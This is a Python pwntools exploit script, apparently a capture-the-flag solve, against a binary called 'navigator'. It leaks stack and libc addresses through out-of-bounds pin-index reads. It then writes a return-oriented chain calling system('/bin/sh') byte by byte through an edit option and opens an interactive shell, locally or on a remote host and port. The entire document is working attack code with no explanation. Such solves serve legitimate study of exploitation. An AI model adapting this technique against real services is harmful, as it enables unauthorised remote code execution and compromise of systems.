from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./navigator_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6")
_arch = 64
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _view(idx):
    _op(b'>> ', b'2\n')
    _op(b'Pin index >> ', str(idx).encode() + b'\n')

def _edit(idx, _val):
    return b'1\n' + str(idx).encode() + b'\n' + _val + b'\n'

def _leak(_offset):
    _ret = b''
    for i in range(_offset, _offset + 8):
        _view(i)
        chall.recvuntil(b'Pin:\n')
        _ret += chall.recv(1)
    return int.from_bytes(_ret, 'little')

def  _write(_offset, _val):
    _ret = b''
    for i in _val:
        _ret += _edit(_offset, i.to_bytes(1, 'big'))
        _offset += 1
    return _ret

def main():
    _stack = _leak(-104)
    libc.address = _leak(-256) - 0x217600
    _log("Stack", _stack)
    _log("Libc", libc.address)
    _pop_rdi = libc.address + 0x2a3e5
    _payload = _write(344, p(_pop_rdi) + p(next(libc.search(b'/bin/sh'))))
    _payload += _write(344 + 16, p(_pop_rdi + 1) + p(libc.sym['system']))
    chall.sendlineafter(b'>> ', _payload)
    check()

if __name__ == "__main__":
    main()
